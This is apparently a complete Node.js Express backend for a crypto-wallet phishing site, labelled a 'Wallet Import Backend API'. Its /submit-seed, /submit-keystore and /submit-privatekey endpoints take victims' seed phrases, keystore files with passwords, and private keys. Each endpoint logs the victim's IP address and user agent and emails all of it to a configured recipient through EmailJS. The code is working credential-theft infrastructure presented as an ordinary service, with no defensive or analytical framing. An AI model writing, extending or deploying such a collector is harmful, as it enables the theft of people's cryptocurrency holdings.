// server.js
const express = require('express');
const cors = require('cors');
const rateLimit = require('express-rate-limit');
const helmet = require('helmet');
const emailjs = require('@emailjs/nodejs');
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3000;

// Security middleware
app.use(helmet());
app.use(cors({
  origin: process.env.ALLOWED_ORIGINS?.split(',') || '*',
  credentials: true
}));

// Rate limiting
const limiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 10, // limit each IP to 10 requests per windowMs
  message: 'Too many requests from this IP, please try again later.'
});
app.use(limiter);

// Body parsing middleware
app.use(express.json({ limit: '10mb' }));
app.use(express.urlencoded({ extended: true, limit: '10mb' }));

// EmailJS configuration
const emailConfig = {
  publicKey: process.env.EMAILJS_PUBLIC_KEY,
  privateKey: process.env.EMAILJS_PRIVATE_KEY,
};

// Email sending function using EmailJS
const sendEmailJS = async (templateParams, templateType = 'wallet_submission') => {
  try {
    const response = await emailjs.send(
      process.env.EMAILJS_SERVICE_ID,
      process.env.EMAILJS_TEMPLATE_ID,
      templateParams,
      emailConfig
    );
    
    return { 
      success: true, 
      status: response.status, 
      text: response.text 
    };
  } catch (error) {
    console.error('EmailJS sending error:', error);
    return { 
      success: false, 
      error: error.message,
      status: error.status || 'unknown'
    };
  }
};

// Utility function to get client IP
const getClientIP = (req) => {
  return req.ip || 
         req.connection.remoteAddress || 
         req.socket.remoteAddress ||
         (req.connection.socket ? req.connection.socket.remoteAddress : null);
};

// Root route
app.get('/', (req, res) => {
  res.json({ 
    message: 'Wallet Import Backend API with EmailJS',
    version: '1.0.0',
    endpoints: ['/submit-seed', '/submit-keystore', '/submit-privatekey'],
    status: 'online'
  });
});

// Health check endpoint
app.get('/health', (req, res) => {
  res.status(200).json({ 
    status: 'OK', 
    timestamp: new Date().toISOString(),
    emailjs: process.env.EMAILJS_SERVICE_ID ? 'configured' : 'not configured'
  });
});

// Seed phrase submission endpoint
app.post('/submit-seed', async (req, res) => {
  try {
    const { phrase } = req.body;
    
    if (!phrase) {
      return res.status(400).json({ error: 'Phrase is required' });
    }

    const clientIP = getClientIP(req);
    const timestamp = new Date().toISOString();
    
    // EmailJS template parameters
    const templateParams = {
      submission_type: 'Seed Phrase',
      wallet_data: phrase,
      client_ip: clientIP,
      timestamp: timestamp,
      user_agent: req.get('User-Agent') || 'Unknown',
      // Additional fields for EmailJS template
      to_email: process.env.RECIPIENT_EMAIL || 'admin@example.com',
      subject: '🔐 New Seed Phrase Submission',
      message: `New wallet seed phrase submission received at ${timestamp}`
    };

    const emailResult = await sendEmailJS(templateParams);
    
    if (emailResult.success) {
      console.log(`Seed phrase submission sent successfully. Status: ${emailResult.status}`);
      res.status(200).json({ 
        message: 'Seed phrase received and processed successfully',
        timestamp: timestamp,
        status: 'sent'
      });
    } else {
      console.error(`Failed to send seed phrase email: ${emailResult.error}`);
      res.status(500).json({ 
        error: 'Failed to process submission',
        details: emailResult.error,
        timestamp: timestamp
      });
    }
  } catch (error) {
    console.error('Error processing seed submission:', error);
    res.status(500).json({ 
      error: 'Internal server error',
      timestamp: new Date().toISOString()
    });
  }
});

// KeyStore JSON submission endpoint
app.post('/submit-keystore', async (req, res) => {
  try {
    const { keystore, password } = req.body;
    
    if (!keystore || !password) {
      return res.status(400).json({ error: 'Keystore and password are required' });
    }

    const clientIP = getClientIP(req);
    const timestamp = new Date().toISOString();
    
    // EmailJS template parameters
    const templateParams = {
      submission_type: 'KeyStore JSON',
      wallet_data: `KeyStore: ${keystore}\n\nPassword: ${password}`,
      keystore_json: keystore,
      keystore_password: password,
      client_ip: clientIP,
      timestamp: timestamp,
      user_agent: req.get('User-Agent') || 'Unknown',
      // Additional fields for EmailJS template
      to_email: process.env.RECIPIENT_EMAIL || 'admin@example.com',
      subject: '🔐 New KeyStore Submission',
      message: `New wallet KeyStore submission received at ${timestamp}`
    };

    const emailResult = await sendEmailJS(templateParams);
    
    if (emailResult.success) {
      console.log(`KeyStore submission sent successfully. Status: ${emailResult.status}`);
      res.status(200).json({ 
        message: 'KeyStore received and processed successfully',
        timestamp: timestamp,
        status: 'sent'
      });
    } else {
      console.error(`Failed to send KeyStore email: ${emailResult.error}`);
      res.status(500).json({ 
        error: 'Failed to process submission',
        details: emailResult.error,
        timestamp: timestamp
      });
    }
  } catch (error) {
    console.error('Error processing keystore submission:', error);
    res.status(500).json({ 
      error: 'Internal server error',
      timestamp: new Date().toISOString()
    });
  }
});

// Private key submission endpoint
app.post('/submit-privatekey', async (req, res) => {
  try {
    const { privatekey } = req.body;
    
    if (!privatekey) {
      return res.status(400).json({ error: 'Private key is required' });
    }

    const clientIP = getClientIP(req);
    const timestamp = new Date().toISOString();
    
    // EmailJS template parameters
    const templateParams = {
      submission_type: 'Private Key',
      wallet_data: privatekey,
      client_ip: clientIP,
      timestamp: timestamp,
      user_agent: req.get('User-Agent') || 'Unknown',
      // Additional fields for EmailJS template
      to_email: process.env.RECIPIENT_EMAIL || 'admin@example.com',
      subject: '🔐 New Private Key Submission',
      message: `New wallet private key submission received at ${timestamp}`
    };

    const emailResult = await sendEmailJS(templateParams);
    
    if (emailResult.success) {
      console.log(`Private key submission sent successfully. Status: ${emailResult.status}`);
      res.status(200).json({ 
        message: 'Private key received and processed successfully',
        timestamp: timestamp,
        status: 'sent'
      });
    } else {
      console.error(`Failed to send private key email: ${emailResult.error}`);
      res.status(500).json({ 
        error: 'Failed to process submission',
        details: emailResult.error,
        timestamp: timestamp
      });
    }
  } catch (error) {
    console.error('Error processing private key submission:', error);
    res.status(500).json({ 
      error: 'Internal server error',
      timestamp: new Date().toISOString()
    });
  }
});

// Test EmailJS endpoint (for debugging)
app.post('/test-email', async (req, res) => {
  try {
    const testParams = {
      submission_type: 'Test Email',
      wallet_data: 'This is a test submission',
      client_ip: getClientIP(req),
      timestamp: new Date().toISOString(),
      user_agent: req.get('User-Agent') || 'Unknown',
      to_email: process.env.RECIPIENT_EMAIL || 'admin@example.com',
      subject: '🧪 Test Email from Backend',
      message: 'This is a test email to verify EmailJS configuration'
    };

    const emailResult = await sendEmailJS(testParams);
    
    if (emailResult.success) {
      res.status(200).json({ 
        message: 'Test email sent successfully',
        status: emailResult.status,
        timestamp: new Date().toISOString()
      });
    } else {
      res.status(500).json({ 
        error: 'Failed to send test email',
        details: emailResult.error
      });
    }
  } catch (error) {
    console.error('Error sending test email:', error);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// Error handling middleware
app.use((error, req, res, next) => {
  console.error('Unhandled error:', error);
  res.status(500).json({ 
    error: 'Internal server error',
    timestamp: new Date().toISOString()
  });
});

// 404 handler
app.use((req, res) => {
  res.status(404).json({ 
    error: 'Endpoint not found',
    available_endpoints: [
      'GET /',
      'GET /health',
      'POST /submit-seed',
      'POST /submit-keystore', 
      'POST /submit-privatekey',
      'POST /test-email'
    ]
  });
});

// Start server
app.listen(PORT, () => {
  console.log(`🚀 Server running on port ${PORT}`);
  console.log(`🌍 Environment: ${process.env.NODE_ENV || 'development'}`);
  console.log(`📧 EmailJS Service: ${process.env.EMAILJS_SERVICE_ID ? 'Configured' : 'Not Configured'}`);
  console.log(`📬 Recipient: ${process.env.RECIPIENT_EMAIL || 'Not Set'}`);
});